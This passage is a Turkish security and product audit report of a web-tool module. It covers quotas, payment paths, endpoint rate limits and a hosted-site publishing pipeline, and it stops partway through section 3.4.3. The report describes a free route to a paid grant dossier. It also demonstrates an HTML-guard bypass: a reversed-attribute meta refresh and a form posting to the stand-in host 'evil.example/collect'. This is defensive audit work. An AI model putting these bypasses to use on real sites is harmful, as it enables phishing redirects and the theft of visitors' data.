# yetkin.ai — Faz 6: `/tezgah` Modülü Derin Tespit Raporu

**Tarih:** 2026-12-25  
**Kapsam:** `/tezgah`, `/tezgah/sitelerim`, `app/api/tezgah/**` altındaki 29 endpoint, ilgili `components/tezgah/**`, `lib/tezgah/**` ve hosted-site yayın hattı  
**Mod:** READ-ONLY audit — ürün/kaynak kodunda hiçbir değişiklik yapılmadı; yalnız bu rapor dosyası yazıldı.  
**Yöntem:** Tarayıcı kullanılmadı. Statik kod incelemesi, endpoint/auth/rate-limit envanteri ve zararsız bir `tsx` doğrulama çağrısı yapıldı. LLM çağrısı veya ödeme işlemi tetiklenmedi.

**Öncelik tanımı:** `P0` canlı gelir/güvenlik kontrolünü doğrudan atlatan kanıtlı açık; `P1` yüksek ticari, güvenlik veya erişilebilirlik etkisi; `P2` orta düzey tutarlılık/performans/operasyon riski; `P3` düşük riskli iyileştirme.

---

## 1. Modül Sağlık Özeti

### Genel skor: **76/100**

| Alan | Skor | Kısa hüküm |
|---|---:|---|
| Güvenlik ve ödeme doğruluğu | 74 | Paid-lane, SSRF ve bütçe zırhı güçlü; ancak hibe tam dosya bypass'ı ve hosted HTML güven sınırı ciddi. |
| Kota ve dönüşüm | 75 | Kota duvarı ve misafir checkout görünür; misafir idempotency ve fiili kota tavanı ayrışıyor. |
| Dükkan → Sitelerim köprüsü | 80 | Yerel taslak → arşiv → taslak site → ödeme akışı iyi kurulmuş; hosting içerik güvenliği ve SEO paket tutarlılığı zayıf. |
| Teknik sağlık / performans | 78 | Endpoint hijyeni genel olarak iyi; public DB okumaları rate-limitsiz ve istemci/owner-board yükü belirgin. |

### En kritik 5 bulgu

| # | Öncelik | Bulgu | Etki | Kısa kanıt |
|---|---------|-------|------|------------|
| 1 | **P0** | **"Tek seferlik ödemeli" denen Tam Hibe Proje Dosyası, public `/api/tezgah/grant/generate` ucuna `details` gönderilerek ücretsiz üretilebiliyor.** Paid uç aynı motoru `quotaMode:"prepaid"` ile çağırıyor; public uç ise günlük/aylık normal kota ile aynı tam `dossier` nesnesini döndürüyor. | Ücretli ürünün ana içeriği doğrudan bedava alınabilir. Misafir JSON alır; ücretsiz üye ayrıca arşive yazılmış tam metni alır. | `app/api/tezgah/grant/generate/route.ts:15-21,46-53,90`; `lib/tezgah/grant/schema.ts:47-65`; `lib/tezgah/grant/engine.ts:155-167,316-360,388-475`; `lib/tezgah/grant/paid-dossier.ts:59-64,104-110,167-172`; ürün vaadi `components/hibe/project-desk.tsx:241-243`, `lib/pricing/public-vitrine.ts:351-370`. |
| 2 | **P1** | **Hosted yayın içeriği için güven sınırı zayıf: misafir çıktısı sahiplenme ucu keyfî `dukkan`/`mobil` HTML'i arşive yazabiliyor; publish bunu güvenilir üretilmiş çıktı gibi kabul ediyor. HTML guard meta-refresh'i öznitelik sırasına göre kaçırıyor ve harici form action'a izin veriyor.** | `yetkin.ai/v/<slug>` altında statik phishing/yönlendirme içeriği barındırma ve alan adı itibarı kaybı riski. Betik çalışmaz ama form/post ve meta refresh yeterli abuse yüzeyidir. | `app/api/tezgah/claim-guest/route.ts:23-39,94-107`; `lib/tezgah/hosting/publish.ts:80-98`; `lib/tezgah/hosting/html-guard.ts:25-38`; iframe izinleri `app/(hosted)/v/[slug]/page.tsx:29,83-89`. Dinamik doğrulama aşağıda §3.3.3'te. |
| 3 | **P1** | **Public `GET /api/tezgah/quota` ve `GET /api/tezgah/offers` rate-limitsiz ve önbelleksiz DB okuması yapıyor.** `quota` her araç değişiminde çağrılıyor; `offers` hem misafir checkout hem üye upgrade kartından çağrılıyor. | Kolayca tekrarlanabilen DB yükü, maliyet ve kullanılabilirlik riski; yoğun trafikte kota rozetleri ve satın alma kartları yavaşlar. | `app/api/tezgah/quota/route.ts:44-79`; `app/api/tezgah/offers/route.ts:9-14`; `lib/tezgah/offers.ts:35-44`; istemci çağrıları `components/tezgah/workbench.tsx:1558-1580`, `components/tezgah/upgrade-card.tsx:56-74`. |
| 4 | **P1** | **Hibe için dış bağlantılar ve eski `/tezgah?tool=grant` adresi anonim kullanıcıyı ürün yerine login duvarına atıyor.** `grant` masadan kaldırılmış; redirect `/panel/hibe?sekme=proje`'ye gidiyor, bu sayfa oturum istiyor. | B2B outreach ve koç yönlendirmesinden gelen yüksek niyetli anonim trafik, kamu vitrini yerine giriş formunda kesiliyor. | `lib/kernel/outreach/policy.ts:21-26`; `lib/kernel/admin/b2b-outbound.ts:14-16`; `lib/career/coach-contract.ts:107-120`; redirect `app/tezgah/page.tsx:29-32` + `lib/tezgah/catalog.ts:893-900`; oturum kapısı `app/(kernel)/panel/hibe/page.tsx:21`. |
| 5 | **P2** | **Misafir üretimlerinde istemci `Idempotency-Key` göndermiyor; üstelik çerez silinince/gönderilmezse yeni cihaz kovası açıldığı için "3/gün" ve "ömür boyu 1 tetkik" ürün kotası fiilen IP başına 24/gün sert tavana dönüşüyor.** | Çift tık/retry'da hak çift düşebilir; bilinçli kullanıcı ücretsiz üretim ve tetkik kotasını önemli ölçüde genişletebilir. | anahtar yalnız üyeye: `components/tezgah/workbench.tsx:1481-1490`; sunucuda opsiyonel: `lib/tezgah/command-key.ts:3-15`; çerez yoksa yeni kimlik `lib/tezgah/guest-device.ts:68-92,132-136`; 24/gün kabulü `lib/kernel/security/http-rate-limit.ts:70-76`. |

---

## 2. Önceliklendirilmiş Sorun Listesi

### P0 — Acil / doğrudan gelir kontrolü bypass'ı

1. **Tam Hibe Proje Dosyası public generate ucundan ücretsiz üretilebiliyor.**  
   Ücretli olması gereken ikinci aşama `details` public schema'da opsiyonel ve aynı LLM/dossier kolunu açıyor.  
   Kanıt: `app/api/tezgah/grant/generate/route.ts:15-21,46-53,90`; `lib/tezgah/grant/schema.ts:47-65`; `lib/tezgah/grant/engine.ts:316-360,388-475`. Ücretli yol: `app/api/tezgah/grant/dossier/route.ts:9-14`; `lib/tezgah/grant/paid-dossier.ts:59-64,104-110,167-190`.

### P1 — Yüksek güvenlik / gelir / dönüşüm etkisi

2. **Hosted HTML güven sınırı ve arşiv provenance açığı.**  
   `claim-guest` herhangi bir `toolKey` ve 80 KB'a kadar keyfî `outputContent` kabul ediyor; `publishHostedSite` yalnız `toolKey` ve sahiplik kontrolü sonrası bu içeriği yayın kaynağı sayıyor. Guard betikleri engelliyor ama meta-refresh'in öznitelik sırası değiştirilmiş biçimini ve harici form action'ı geçiriyor.  
   Kanıt: `app/api/tezgah/claim-guest/route.ts:23-39,94-107`; `lib/tezgah/hosting/publish.ts:80-98`; `lib/tezgah/hosting/html-guard.ts:25-38`.

3. **`quota` ve `offers` public GET uçlarında rate-limit/cache yok.**  
   İki uç da DB'ye inebilir; kenar rate-limit matcher bu yolları kapsamıyor.  
   Kanıt: `app/api/tezgah/quota/route.ts:44-79`; `app/api/tezgah/offers/route.ts:9-14`; `lib/tezgah/offers.ts:35-44`; matcher `lib/kernel/security/http-rate-limit.ts:234-270`.

4. **Hibe dış bağlantıları login duvarına düşüyor.**  
   Outreach/B2B/coach linkleri hâlâ `/tezgah?tool=grant`; bu adres `/panel/hibe?sekme=proje`'ye taşınıyor ve panel `requirePageSession` istiyor.  
   Kanıt: `lib/kernel/outreach/policy.ts:21-26`; `lib/kernel/admin/b2b-outbound.ts:14-16`; `lib/career/coach-contract.ts:107-120`; `lib/tezgah/catalog.ts:893-900`; `app/(kernel)/panel/hibe/page.tsx:21`.

### P2 — Orta düzey tutarlılık, kota ve performans riski

5. **Misafir istemcisi idempotency anahtarı basmıyor.**  
   `productionHeaders()` anahtarı yalnız `signedIn` iken ekliyor; sunucu anahtarsız ücretsiz tüketimi kabul ediyor. Ücretli kredi hattında anahtar zorunlu ama ücretsiz/misafir hattında değil.  
   Kanıt: `components/tezgah/workbench.tsx:1481-1490,1500-1515`; `lib/tezgah/command-key.ts:3-15`; `lib/tezgah/quota.ts:951-993,1027-1042`.

6. **Misafir kota modeli ürün metniyle ayrışıyor.**  
   Cihaz+IP karması CGNAT adaleti için iyi; fakat çerez taşımayan/silen her istek yeni cihaz kimliği alıyor. Kod bunu bilinçli kabul edip IP başına 24/gün patlama tavanı koymuş. Bu, "bugünkü 3 ücretsiz hak" ve tetkikte "ömür boyu 1" vaadinin teknik olarak katı olmadığı anlamına gelir.  
   Kanıt: `lib/tezgah/guest-device.ts:68-92,132-136`; `lib/tezgah/quota.ts:41-47,355-359`; `lib/kernel/security/http-rate-limit.ts:70-76`; ürün metinleri `lib/tezgah/catalog.ts:84-119`.

7. **Hosted SEO/Schema paket kapısı tutarsız.**  
   Plan kurallarında JSON-LD/Schema yalnız `kurumsal` pakette; revizyon tarafı düşük paketten JSON-LD'yi siliyor. Buna karşılık kamu üst sayfa her canlı siteye `LocalBusiness` JSON-LD basıyor ve `tier` alanını okumuyor. Ayrıca ana içerik `iframe srcDoc` içinde olduğundan "SEO desteği"nin arama motoru açısından gücü sınırlı.  
   Kanıt: `lib/tezgah/hosting/plans.ts:34-35,64-70,95-99`; `lib/tezgah/hosting/revise-guard.ts:38-41`; `app/(hosted)/v/[slug]/page.tsx:42-47,74-89`; `lib/tezgah/hosting/store.ts:28-37`; `lib/tezgah/hosting/json-ld.ts:8-32`.

8. **`GUEST_SUBJECT_SALT` için üretim build kapısı yok.**  
   Runtime env yoksa süreç-içi rastgele tuz üretip `operator_attention` logluyor; çok instance'ta imza/kota kovaları ayrışır. Rate-limit için OPS-5 üretim build kapısı var, tuz için aynı zorunluluk uygulanmıyor. `.env.example` zorunlu diyor ama bu build'de mühürlenmemiş.  
   Kanıt: `lib/kernel/ai/assistant-guest-actor.ts:15-22,45-65`; `.env.example:336-340`; rate-limit karşı örnek `scripts/ops-runtime-readiness-lib.ts:369-421`.

9. **`workbench.tsx` istemci yükü çok büyük.**  
   Dosya 3.513 satır / 139.784 bayt. Önizleme bileşenleri `dynamic(ssr:false)` ile ayrılmış; ancak PDF/DOCX/ZIP/pro-studio builder'ların bir kısmı doğrudan ana modüle import ediliyor. Mobil ilk yüklemede parse/execute maliyeti büyür.  
   Kanıt: `components/tezgah/workbench.tsx` dosya ölçümü; dynamic ayrıştırma `components/tezgah/workbench.tsx:252-284`; doğrudan importlar `components/tezgah/workbench.tsx:122-130` ve devamı.

10. **`loadHostedOwnerBoard` gereksiz `publishedHtml` taşıyor.**  
    50 siteye kadar `publishedHtml` ve `draftHtml` seçiliyor; `OwnerSiteView` içinde `publishedHtml` yok. 400 KB tavanıyla teorik olarak çok büyük cevap/bellek yükü oluşabilir.  
    Kanıt: `lib/tezgah/hosting/owner-board.ts:26-46,74-102`.

### P3 — Düşük riskli operasyon/UX iyileştirmeleri

11. **`POST /api/tezgah/grant/dossier` session ve ödeme kapılı ama ayrı rate-limit taşımıyor.**  
    Benzersiz idempotency anahtarlarıyla rezervasyon satırı şişirilebilir; ekonomik olarak bakiye kapısı var ama DB hijyeni için kullanıcı başına tavan makul.  
    Kanıt: `app/api/tezgah/grant/dossier/route.ts:16-32`.

12. **`GET /api/tezgah/outputs/[id]` sahiplik kapılı ama rate-limitsiz.**  
    Kendi verisini okuyan kullanıcı için düşük risk; yine de oturum başına makul tavan eklenebilir.  
    Kanıt: `app/api/tezgah/outputs/[id]/route.ts:13-55`.

13. **Dükkan önizlemesi kota okuması yapıyor.**  
    `preview` ücretsiz ve hak düşmez ama motor girişinde `peekTezgahQuota` çağrılıyor. Public önizleme yükünde gereksiz DB okuması.  
    Kanıt: `lib/tezgah/dukkan/engine.ts:100-103,140-159`.

14. **Sitelerim birincil CTA'sı misafiri login'e götürüyor; taslak korunsa bile bunu buton metni açık söylemiyor.**  
    Akış aslında yerel taslak kartıyla kurtarılıyor; bu iyi. Ancak "Sitelerime Ekle ve Yayına Hazırla" tıklaması önce auth duvarı gösteriyor. Buton/hint dili "ücretsiz hesap aç, taslak korunur" beklentisini daha görünür kurabilir.  
    Kanıt: `components/tezgah/dukkan-preview.tsx:160-197`; auth kapısı `app/tezgah/sitelerim/page.tsx:22-27`; taslak kurtarma `components/tezgah/hosted-sites-panel.tsx:847-968`.

15. **Hosted license-gap teslim hatası iyi izleniyor ama operatör zincirine bağımlı.**  
    `suspended` veya `no_published_html` durumunda para alınmışken teslim olmaz; sistem bunu bilinçli olarak `license-gap` taramasına bırakıyor. Inngest/cron ve ops heal/refund mevcut; risk kodda değil operasyonel çalışmadaki süreklilikte.  
    Kanıt: `lib/tezgah/hosting/subscription.ts:137-181`; `app/api/(kernel)/jobs/license-gap-scan.ts`; `app/api/(kernel)/cron/license-gap/route.ts`; `scripts/ops-audit-license-gap.ts`.

---

## 3. Detaylı Bulgular

### 3.1 `/tezgah` giriş, araç kataloğu ve kullanıcı akışı

#### 3.1.1 Masaüstünde 10 araç var; `grant` artık masa aracı değil

Katalogda 11 kimlik var (`TEZGAH_TOOL_IDS`), ancak masa listesi 10 araçtır:

- `ecommerce` — E-Ticaret Ürün Kartı
- `proposal` — Müşteri Teklif Yazıcı
- `tetkik` — Web Site Analizi
- `dukkan` — Web Site Oluşturucu
- `mobil` — Mobil Vitrin
- `reklam` — Reklam Metni Paketi
- `pazaryeri` — Pazaryeri Ürün Listesi
- `studio-photo` — Görsel & Ürün Stüdyosu
- `technical-drawing` — Teknik çizim
- `saas-builder` — SaaS/widget üretici

Kanıt: `lib/tezgah/catalog.ts:188-203,248-471` ve devamı. `grant` katalogda duruyor ama masa listesinde yok; relocation kararı `lib/tezgah/catalog.ts:893-900`.

Varsayılan araç `tetkik`: `lib/tezgah/catalog.ts:202-203`. Geçersiz veya boş `?tool=` değeri masada yine varsayılan araca düşüyor: `components/tezgah/workbench.tsx:1588-1629`.

#### 3.1.2 İlk kez gelen kullanıcı için 5 saniye cevabı büyük ölçüde net

İlk ziyaret işaretinde sayfa doğrudan şunu söylüyor:

> "Site adresini yaz, «Analizi Başlat»a bas…"

Kanıt: `app/tezgah/page.tsx:66-74`.

Bu yönlendirme varsayılan araçla (`tetkik`) uyumlu. Formda ayrıca her araç için "Örnekle doldur" var: `components/tezgah/workbench.tsx:2557-2572`. Dolayısıyla ilk kullanıcıya verilen ana eylem net. İyileştirme alanı, 10 aracın grup yoğunluğu; ancak odaklı `?tool=` girişinde hero kapatılıp kompakt şeride geçiliyor: `app/tezgah/page.tsx:33-35`, `components/tezgah/workbench.tsx:1158-1162`.

#### 3.1.3 `?tool=dukkan` Faz 5 CTA'ları için doğru yere iniyor

`?tool=dukkan` geçerli bir masa aracı; focus mode'da Web Site Oluşturucu açılıyor. Geçersiz değerler tetkik'e düşüyor. Kırık/eski araç olarak tek problemli geçiş `grant`: masa dışına taşınmış ama dış linkler hâlâ eski adresi kullanıyor.

#### 3.1.4 P1 — Hibe linkleri anonim kullanıcıyı kamu vitrine değil login duvarına götürüyor

Bağlantı kaynakları:

- Outreach vertical link: `HIBE: "https://yetkin.ai/tezgah?tool=grant"` — `lib/kernel/outreach/policy.ts:21-26`
- B2B outbound: `B2B_GRANT_URL` — `lib/kernel/admin/b2b-outbound.ts:14-16`
- Career coach tool kartı: `href: "/tezgah?tool=grant"` — `lib/career/coach-contract.ts:107-110`

`/tezgah` sunucusu bu aracı relocated sayıyor:

- `app/tezgah/page.tsx:29-32`
- `lib/tezgah/catalog.ts:893-900` → `/panel/hibe?sekme=proje`

Panel ise ilk satırda oturum istiyor: `app/(kernel)/panel/hibe/page.tsx:21`.

Bu karar kayıtlı kullanıcı için doğru olabilir; fakat outreach'in hedefi anonimdir. Kamu yüzeyi zaten var: `app/(public)/hibe/page.tsx`. Bu sayfa ücretsiz ön uygunluk, fiyat ve panel CTA'sını dürüstçe anlatıyor. Dış trafik önce buraya inmeli; login ancak kullanıcı dosya üretmeye karar verince istenmeli.

---

### 3.2 Ücretsiz kota, kota duvarı ve Tezgâh Pro / kredi dönüşümü

#### 3.2.1 Kota modeli kodda net ve güçlü

Ana sabitler:

| Hat | Kural | Kanıt |
|---|---|---|
| Misafir | günlük 3 lite üretim | `lib/tezgah/catalog.ts:33-41` |
| Ücretsiz üye | aylık 30 kredi | `lib/tezgah/catalog.ts:43-50` |
| Pro | 30 gün / 500 üretim, otomatik yenileme yok | `lib/tezgah/catalog.ts:52-58`; `lib/tezgah/paid-lane.ts:34-40` |
| Devir | kullanılmayanın %50'si, taban havuzun %50'siyle sınırlı | `lib/tezgah/catalog.ts:60-67`; hesap `lib/tezgah/quota.ts:468-493` |
| Tetkik | hesap/cihaz başına lifetime 1 + domain başına 1 çift kilit | `lib/tezgah/catalog.ts:69-73,103-123` |
| Tekil kredi paketi | 10 üretim | `lib/tezgah/catalog.ts:139` |

Kota tüketimi Prisma transaction içinde komut anahtarıyla idempotent tasarlanmış: `lib/tezgah/quota.ts:231-300`. LLM boş dönerse hak iade ediliyor: `lib/tezgah/engine.ts:175-190`. Ücretli kredi hold/commit akışı `RESERVED → PROVIDER_DONE → SETTLED` ve ledger idempotency ile korunuyor: `lib/tezgah/paid-lane.ts:291-470`.

#### 3.2.2 Kota duvarı görünür ve ticari olarak iyi kurulmuş

Duvar koşulları `components/tezgah/workbench.tsx:1632-1655`; olay ölçümü `1663-1675`.

Misafir kartında:

- Google ile devam,
- ücretsiz kayıt,
- kayıt olmadan Pro satın alma (`TezgahGuestCheckoutCard`)

birlikte var: `components/tezgah/workbench.tsx:2512-2535`.

Üye kartında `TezgahUpgradeCard` ve "otomatik yenileme yok" açıklaması var: `components/tezgah/workbench.tsx:2539-2549`.

Tetkik özelinde "Pro paket tetkik hakkı açmaz" açıkça yazıyor; bu dürüstlük açısından güçlü: `components/tezgah/workbench.tsx:3131-3152`.

#### 3.2.3 Misafir checkout teknik olarak iyi korunuyor

Public ama sıkı:

- `guestCheckoutIp` 5/10 dk,
- `Idempotency-Key` zorunlu,
- tutar istekten değil katalogdan,
- ödeme öncesi hesap açılmıyor,
- kayıtlı e-posta misafir işlemi yapamıyor,
- claim token 32 bayt rastgele ve 14 gün ömürlü.

Kanıt: `app/api/tezgah/guest-checkout/route.ts:17-31,34-71`; `lib/tezgah/guest-checkout.ts:34-55,84-88,250-258`.

Dönüşüm açısından bu kart kota duvarında görünür olduğu için güçlü. Sürtünme fatura künyesi ve iki yasal onaydan oluşuyor; bunlar gereklilik gibi görünüyor, kasıtlı engel değil.

#### 3.2.4 P2 — Misafir idempotency eksikliği çift kota düşümüne açık

İstemci anahtarı yalnız `signedIn` iken basıyor (`components/tezgah/workbench.tsx:1481-1490`). Sunucu anahtar yoksa ücretsiz hattı kabul ediyor: `lib/tezgah/command-key.ts:3-15`. `consumeTezgahQuota` komut yoksa da `tryConsume` yapıyor: `lib/tezgah/quota.ts:951-993`.

Sonuç: misafir çift tıklarsa veya tarayıcı/ağ retry yaparsa aynı niyet iki ayrı üretim sayılabilir. Ücretli hat bu konuda daha sıkı; ücretsiz misafir hattında da anahtar üretmek teknik olarak kolay.

#### 3.2.5 P2 — "3/gün" ve "ömür boyu 1" teknik olarak sert kota değil

Misafir cihaz çerezi yoksa sistem yeni rastgele cihaz kimliği üretiyor: `lib/tezgah/guest-device.ts:68-92`. Kota öznesi `ip + device` hash'i: `lib/tezgah/quota.ts:355-359`.

Bu tasarım paylaşılan IP adaleti için iyi; ancak kötü niyetli kullanıcı çerezi saklamazsa her istekte yeni kova doğar. Kod bunu gizlemiyor; IP başına 24/gün ek sert tavan bilinçli konmuş: `lib/kernel/security/http-rate-limit.ts:70-76`.

Dolayısıyla doğru ifade şu olmalı:

- normal tarayıcı davranışında ürün kotası 3/gün veya tetkik lifetime 1;
- gerçek maliyet patlama tavanı IP başına 24/gün;
- iki sayı birbirinin yerine geçmez.

Bu bir "kırılma"dan çok bilinçli gevşekliğin ürün copy'si ve ölçümle uyumlaştırılması gereken riskidir.

#### 3.2.6 P1 — Public kota ve teklif okuma uçları DB yüküne açık

`GET /api/tezgah/quota` auth public ve route içinde rate-limit yok: `app/api/tezgah/quota/route.ts:18-20,44-79`. `peekTezgahQuota` Pro aboneliği, kota satırı, kredi bakiyesi ve paket fiyatı gibi birkaç kaynağa inebiliyor.

`GET /api/tezgah/offers` da public ve rate-limitsiz: `app/api/tezgah/offers/route.ts:6-14`. Her çağrıda 3 katalog okuması + oturumluysa Pro/billing okuması yapılıyor: `lib/tezgah/offers.ts:35-44`.

İstemci bu uçları sık çağırıyor:

- her araç değişiminde quota: `components/tezgah/workbench.tsx:1558-1580`
- upgrade kart mount'unda offers: `components/tezgah/upgrade-card.tsx:56-74`
- guest checkout açılışında offers: `components/tezgah/guest-checkout-card.tsx:43-57`

Bu endpoint'lerin cevabı kişiye özel olabilir; tam CDN cache her zaman uygun değil. Ancak IP başına makul rate-limit, katalog fiyatlarının kısa süreli cache'i ve quota cevabında daha dar okuma düşük riskli tedavidir.

---

### 3.3 Dükkan → `/tezgah/sitelerim` → yayın paketi köprüsü

#### 3.3.1 Akışın iyi kurulmuş tarafı

Akış şöyle:

1. Kullanıcı `/tezgah?tool=dukkan` içinde filigranlı önizleme üretir.
2. Son taslak localStorage/sessionStorage'a yazılır: `lib/tezgah/dukkan/latest-draft.ts:1-5,141-168`.
3. "Sitelerime Ekle ve Yayına Hazırla" `/tezgah/sitelerim`'e gider: `components/tezgah/dukkan-preview.tsx:160-163`.
4. Oturum yoksa login'e düşer: `app/tezgah/sitelerim/page.tsx:22-27`.
5. Oturumlu panelde `LatestDraftCard` yerel taslağı okur: `components/tezgah/hosted-sites-panel.tsx:847-864`.
6. Taslak önce `/api/tezgah/claim-guest` ile arşive yazılır: `components/tezgah/hosted-sites-panel.tsx:877-916`.
7. `/api/tezgah/dukkan/publish` ile hosted-site kaydı açılır: `components/tezgah/hosted-sites-panel.tsx:937-968`.
8. Kayıt `draft` doğar; canlı yayın ancak ödeme sonrası `active` olur: `lib/tezgah/hosting/publish.ts:61-70`; teslim `lib/tezgah/hosting/subscription.ts:133-195`.
9. Panelde kullanıcıya net "1) taslağı ekle → 2) listede görünür → 3) yayın paketini başlat" anlatımı var: `components/tezgah/hosted-sites-panel.tsx:806-816,1017-1033`.

Bu zincir ürün açısından anlaşılır ve kayıp taslak riskini azaltıyor.

#### 3.3.2 Yayın güvenliğinde güçlü taraflar

- Başkasının arşiv çıktısı veya sitesi 404/409 arkasında kalıyor: `lib/tezgah/hosting/publish.ts:80-86,99-108`.
- Hesap başına site kotası 10: `lib/tezgah/hosting/site-gate.ts:17-24`; kontrol `publish.ts:109-121`.
- Aynı işletme için ikinci kopya engelleniyor: `publish.ts:122-136`.
- Yeni kayıt ödeme olmadan canlı değil: `publish.ts:61-70`.
- Canlılık kuralı tek fonksiyonda: `lib/tezgah/hosting/site-gate.ts:61-79`.
- CLEARED teslim `FOR UPDATE` + `appliedMerchantOids` ile idempotent: `lib/tezgah/hosting/subscription.ts:152-195`.
- Özel alan adı tier ve DNS doğrulaması istiyor; platform hostları reddediliyor.
- Kamu sayfası yayında değilse noindex ve varlık sızdırmayan ortak ekran basıyor: `app/(hosted)/v/[slug]/page.tsx`.

#### 3.3.3 P1 — Hosted HTML guard kanıtlı bypass içeriyor

`inspectHostedHtml` şu kontrolleri yapıyor: script yok, `javascript:` yok, event attribute yok, iframe/object/embed/base/meta-refresh yok, 400 KB tavan (`lib/tezgah/hosting/html-guard.ts:14-38`).

Ancak meta-refresh regex'i yalnız `<meta http-equiv=...>` öznitelik sırasını yakalıyor. Salt-okunur `npx tsx -e` doğrulaması (üretim/LLM çağrısı yok):

```text
normal   {"ok":false,"reason":"Yayınlanacak sayfada gömülü çerçeve veya yönlendirme bulunamaz."}
reversed {"ok":true,"bytes":104}
form     {"ok":true,"bytes":114}
```

Yani:

- `<meta http-equiv="refresh" content="0;url=...">` reddediliyor;
- `<meta content="0;url=..." http-equiv="refresh">` **kabul ediliyor**;
- `<form action="https://evil.example/collect" method="post">` **kabul ediliyor**.

Kamu sayfası iframe'i script ve same-origin olmadan sandbox'luyor; bu iyi. Fakat sandbox bilinçli olarak `allow-popups` ve `allow-forms` içeriyor: `app/(hosted)/v/[slug]/page.tsx:29`. Meta refresh iframe içi navigasyonla dış içeriği yükleyebilir; form ise dış uca veri postalayabilir. Dolayısıyla "script yok" tek başına abuse güvenliği değildir.

#### 3.3.4 P1 — Arşiv provenance açığı guard'ın önemini büyütüyor

Normal güvenilir akışta `dukkan` HTML'i sunucuda deterministik şablondan üretiliyor. Fakat `claim-guest` şeması herhangi bir katalog `toolKey` ve istemci gövdeli `outputContent` kabul ediyor:

- `toolKey` yalnız katalog üyeliğiyle doğrulanıyor,
- içerik `min(1).max(80_000)`,
- dukkan/mobil için ayrı bir imza/şema/üretim kanıtı yok.

Kanıt: `app/api/tezgah/claim-guest/route.ts:23-39`. Kayıt doğrudan arşive yazılıyor: `claim-guest/route.ts:94-107`. Publish ise arşiv satırına güveniyor: `lib/tezgah/hosting/publish.ts:80-98`.

Pro Studio arşiv kayıtlarında bu hata yapılmamış: `/api/tezgah/outputs` yalnız 3 aracı kabul ediyor ve `inspectTezgahArchive` ile şema/boyut/XSS doğrulaması yapıyor: `app/api/tezgah/outputs/route.ts:17-35,119-130`. Dükkan/mobil için de benzer "güvenilir zarf" yaklaşımı gerekli.

Not: `stripTemplatePreviewMark` filigran kaldırmayı bilinçli olarak yerel taslak yayın akışı için yapıyor: `lib/tezgah/template-preview.ts:36-59`; `lib/tezgah/dukkan/latest-draft.ts:180-187`. Bu nedenle "önizleme kopyalanabilir" tek başına yeni bulgu değildir. Asıl sorun keyfî/tamamen değiştirilmiş HTML'in güvenilir şablon çıktısı gibi publish edilebilmesidir.

#### 3.3.5 P2 — Kurumsal paket SEO/Schema vaadi ile gerçek render ayrışıyor

Plan tanımı: `kurumsal.seoSchema = true`, `basit/standart = false` (`lib/tezgah/hosting/plans.ts:59-72`). Revizyon tarafı bu kuralı uyguluyor: düşük tier'da JSON-LD siliniyor (`lib/tezgah/hosting/revise-guard.ts:38-41`). Fakat kamu üst sayfa `buildHostedSiteJsonLd` çağrısını tier kontrolü olmadan yapıyor: `app/(hosted)/v/[slug]/page.tsx:74-82`; okunan public satırda `tier` bile seçilmiyor: `lib/tezgah/hosting/store.ts:28-37`.

Ayrıca asıl görünür HTML `iframe srcDoc` içinde: `app/(hosted)/v/[slug]/page.tsx:83-89`. Title/meta/JSON-LD üst sayfada olsa bile gövde içeriği doğrudan HTML cevabında değil. Güvenlik açısından bu sandbox doğru bir tercih; ancak "SEO desteği" satılan paket özelliği ise arama motoru görünürlüğü açısından zayıf bir implementasyon. Ya teknik yaklaşım değişmeli ya da paket metni bu sınırı dürüstçe yazmalı.

#### 3.3.6 P2 — Owner board ağır okuma yapıyor

`loadHostedOwnerBoard` 50 satıra kadar `publishedHtml` ve `draftHtml` seçiyor: `lib/tezgah/hosting/owner-board.ts:74-102`. `OwnerSiteView` `draftHtml` kullanıyor ama `publishedHtml` alanını taşımıyor: `owner-board.ts:26-46`. 400 KB tavanlı HTML alanları nedeniyle bu sayfa oturumlu kullanıcıda bile gereksiz TTFB/bellek yükü taşıyabilir.

---

### 3.4 Teknik sağlık, API güvenliği ve performans

#### 3.4.1 Endpoint envanteri

`app/api/tezgah/**` altında 29 endpoint tarandı. Özet dağılım:

- **Public LLM/üretim:** `generate`, `grant/generate`, `tetkik/generate`, `dukkan/generate`, `mobil/generate`, `reklam/generate`, `pazaryeri/generate`, `dukkan/autofill`
- **Public hafif/yardımcı:** `grant/match`, `feedback`, `tetkik/preview`, `tetkik/publish`, `quota`, `offers`, `guest-checkout`
- **Session üretim/ödeme:** `studio-photo`, `checkout`, `grant/dossier`, hosted publish/revise/domain/subscribe/visibility/delete/site-meta/approve
- **Session arşiv:** `outputs`, `outputs/[id]`, `claim-guest`

Statik taramada `quota` ve `offers` dışındaki çoğu yazma/public LLM ucunda ya `guardTezgahGenerateRate` ya da `applyHttpRateLimit` bulundu. `grant/dossier` ve `outputs/[id]` ek rate-limit taşımıyor.

#### 3.4.2 Güçlü güvenlik tarafları

**LLM bütçe zırhı fail-closed.** Her `invokeLlm` öncesinde hız → platform günlük cap → kullanıcı günlük token kontrolü var; DB veya sayaç hatası `guard-unavailable` ile kapalı: `lib/kernel/ai/budget-shield.ts:87-144`; gateway çağrıları `lib/kernel/ai/llm-gateway.ts:319,426,606`.

**Tetkik SSRF koruması güçlü.** HTTPS zorunlu, credential/port kısıtlı, özel IP blokları ve DNS pinning var. TOCTOU'ya karşı doğrulanan IP lookup kancasına sabitleniyor: `lib/tezgah/tetkik/guard.ts:133-160,168-205`; `lib/tezgah/tetkik/pinned-dispatcher.ts:70-161`.

**Ödeme tutarları istekten okunmuyor.** Hosted subscribe ve Tezgâh checkout katalog fiyatı kullanıyor; kasa rızası ve idempotency zorunlu: örnek `lib/tezgah/hosting/subscription.ts:91-103`; `app/api/tezgah/checkout/route.ts:24-54`.

**Pro Studio arşivi doğrulanıyor.** `outputs` POST yalnız `studio-photo`, `technical-drawing`, `saas-builder` kabul edip içerik zarfını doğruluyor: `app/api/tezgah/outputs/route.ts:31-36,119-130`.

**Grant match güvenli.** Deterministik, LLM/cüzdan yok, strict zod + il/NACE doğrulaması + rate limit + katalog 503 ayrımı: `app/api/tezgah/grant/match/route.ts:22-87`.

**Edge pipeline.** Frozen-room API, v1 hop/version gate, cookie'li web yazmalarında Origin/Sec-Fetch-Site fail-closed guard, edge rate limit: `proxy.ts:417-449`; `lib/kernel/security/origin-guard.ts:57-103`.

#### 3.4.3 P0 detayı — paid ve free hibe yolları aynı motoru farklı ekonomiyle çağırıyor

Motor imzası `quotaMode?: "daily" | "prepaid"` taşıyor: `lib/tezgah/grant/engine.ts:150-167`. Public generate `quotaMode` vermediği için varsayılan `daily` kalıyor; paid endpoint `prepaid` veriyor: `lib/tezgah/grant/paid-dossier.ts:167-172`.

